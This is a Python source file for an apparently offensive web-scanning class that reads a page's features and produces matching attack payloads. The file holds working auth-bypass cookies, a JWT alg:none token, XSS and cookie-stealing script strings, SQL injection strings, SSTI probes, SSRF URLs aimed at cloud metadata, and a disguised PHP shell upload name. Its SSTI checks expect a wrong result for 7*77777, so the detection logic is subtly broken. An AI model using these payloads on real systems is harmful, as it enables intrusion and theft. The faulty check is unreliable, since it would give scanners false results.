import re
from typing import Dict, List, Any
from urllib.parse import urlparse


class ContextPayloadGenerator:
    """Generates payloads based on PAGE CONTEXT — not random.
    
    If page has login form → generate auth bypass payloads
    If page has file upload → generate webshell payloads
    If page has API → generate IDOR/SSRF payloads
    If page has WebSocket → generate CSWSH payloads
    """

    def analyze_context(self, url: str, headers: Dict, body: str) -> Dict:
        """Analyze page context to determine what attacks are relevant."""
        context = {
            'url': url,
            'has_login_form': False,
            'has_search': False,
            'has_file_upload': False,
            'has_api': False,
            'has_websocket': False,
            'has_admin_references': False,
            'has_payment': False,
            'has_user_profile': False,
            'has_comments': False,
            'has_pagination': False,
            'tech_stack': [],
            'attack_vectors': [],
        }
        
        body_lower = body.lower()
        
        # Detect page features
        if 'type="password"' in body_lower or 'login' in body_lower:
            context['has_login_form'] = True
            context['attack_vectors'].extend(['auth_bypass', 'brute_force', 'credential_stuffing'])
        
        if 'type="search"' in body_lower or 'search' in body_lower:
            context['has_search'] = True
            context['attack_vectors'].extend(['xss', 'sqli', 'ssti'])
        
        if 'type="file"' in body_lower or 'upload' in body_lower:
            context['has_file_upload'] = True
            context['attack_vectors'].extend(['file_upload', 'webshell', 'xss_svg'])
        
        if '/api/' in body_lower or 'fetch(' in body_lower or 'axios' in body_lower:
            context['has_api'] = True
            context['attack_vectors'].extend(['idor', 'ssrf', 'mass_assignment', 'bola'])
        
        if 'websocket' in body_lower or 'ws://' in body_lower:
            context['has_websocket'] = True
            context['attack_vectors'].extend(['websocket_hijacking', 'message_injection'])
        
        if 'admin' in body_lower or 'dashboard' in body_lower:
            context['has_admin_references'] = True
            context['attack_vectors'].extend(['auth_bypass', 'privilege_escalation'])
        
        if any(k in body_lower for k in ['payment', 'checkout', 'transfer', 'price', 'amount']):
            context['has_payment'] = True
            context['attack_vectors'].extend(['race_condition', 'price_manipulation', 'double_spend'])
        
        if 'profile' in body_lower or 'account' in body_lower:
            context['has_user_profile'] = True
            context['attack_vectors'].extend(['idor', 'account_takeover'])
        
        if 'comment' in body_lower or 'review' in body_lower:
            context['has_comments'] = True
            context['attack_vectors'].extend(['stored_xss', 'csrf'])
        
        if 'page=' in body_lower or 'offset=' in body_lower:
            context['has_pagination'] = True
            context['attack_vectors'].extend(['idor', 'data_enumeration'])
        
        # Detect tech stack
        if 'react' in body_lower or '__next_data__' in body_lower:
            context['tech_stack'].append('React/Next.js')
        if 'vue' in body_lower or 'nuxt' in body_lower:
            context['tech_stack'].append('Vue/Nuxt')
        if 'angular' in body_lower:
            context['tech_stack'].append('Angular')
        if 'jquery' in body_lower:
            context['tech_stack'].append('jQuery')
        
        return context

    def generate_context_payloads(self, context: Dict) -> List[Dict]:
        """Generate payloads based on detected context."""
        payloads = []
        
        for vector in set(context['attack_vectors']):
            generator = getattr(self, f'_gen_{vector}', None)
            if generator:
                payloads.extend(generator(context))
        
        return payloads

    def _gen_auth_bypass(self, ctx: Dict) -> List[Dict]:
        return [
            {'name': 'Cookie role=admin', 'payload': {'Cookie': 'role=admin'}, 'type': 'auth_bypass'},
            {'name': 'Cookie user_id=1', 'payload': {'Cookie': 'user_id=1'}, 'type': 'auth_bypass'},
            {'name': 'Default admin/admin', 'payload': 'admin:admin', 'type': 'auth_bypass'},
            {'name': 'JWT alg:none', 'payload': 'eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9.', 'type': 'auth_bypass'},
        ]

    def _gen_xss(self, ctx: Dict) -> List[Dict]:
        payloads = [
            {'name': 'Basic XSS', 'payload': '<script>alert(1)</script>', 'type': 'xss'},
            {'name': 'IMG XSS', 'payload': '<img src=x onerror=alert(1)>', 'type': 'xss'},
        ]
        if ctx.get('has_search'):
            payloads.append({'name': 'Search XSS', 'payload': '"><script>alert(document.domain)</script>', 'type': 'xss'})
        return payloads

    def _gen_sqli(self, ctx: Dict) -> List[Dict]:
        return [
            {'name': 'Auth bypass', 'payload': "admin'--", 'type': 'sqli'},
            {'name': 'UNION SELECT', 'payload': "' UNION SELECT NULL--", 'type': 'sqli'},
            {'name': 'Time blind', 'payload': "' AND SLEEP(5)--", 'type': 'sqli'},
        ]

    def _gen_ssti(self, ctx: Dict) -> List[Dict]:
        return [
            {'name': 'Jinja2 SSTI', 'payload': '{{7*77777}}', 'type': 'ssti', 'expect': '54444329'},
            {'name': 'Freemarker SSTI', 'payload': '${7*77777}', 'type': 'ssti', 'expect': '54444329'},
        ]

    def _gen_idor(self, ctx: Dict) -> List[Dict]:
        return [
            {'name': 'ID enumeration', 'payload': 'Change id=1 to id=2', 'type': 'idor'},
            {'name': 'UUID prediction', 'payload': 'Try common UUIDs', 'type': 'idor'},
        ]

    def _gen_ssrf(self, ctx: Dict) -> List[Dict]:
        return [
            {'name': 'AWS metadata', 'payload': 'http://169.254.169.254/latest/meta-data/', 'type': 'ssrf'},
            {'name': 'Localhost', 'payload': 'http://127.0.0.1', 'type': 'ssrf'},
        ]

    def _gen_file_upload(self, ctx: Dict) -> List[Dict]:
        return [
            {'name': 'PHP shell', 'payload': 'shell.php.jpg', 'type': 'file_upload'},
            {'name': 'SVG XSS', 'payload': '<svg onload=alert(1)>', 'type': 'file_upload'},
        ]

    def _gen_stored_xss(self, ctx: Dict) -> List[Dict]:
        return [
            {'name': 'Comment XSS', 'payload': '<script>alert(document.cookie)</script>', 'type': 'stored_xss'},
            {'name': 'SVG comment', 'payload': '<svg/onload=alert(1)>', 'type': 'stored_xss'},
        ]

    def _gen_websocket_hijacking(self, ctx: Dict) -> List[Dict]:
        return [
            {'name': 'CSWSH', 'payload': 'Cross-site WebSocket hijacking via malicious page', 'type': 'cswh'},
        ]

    def _gen_race_condition(self, ctx: Dict) -> List[Dict]:
        return [
            {'name': 'Double spend', 'payload': 'Send 100 concurrent requests', 'type': 'race_condition'},
        ]

    def _gen_brute_force(self, ctx: Dict) -> List[Dict]:
        return [
            {'name': 'Password list', 'payload': 'Try common passwords', 'type': 'brute_force'},
        ]

    def _gen_price_manipulation(self, ctx: Dict) -> List[Dict]:
        return [
            {'name': 'Negative price', 'payload': 'Change price to -100', 'type': 'price_tampering'},
            {'name': 'Zero price', 'payload': 'Change price to 0', 'type': 'price_tampering'},
        ]
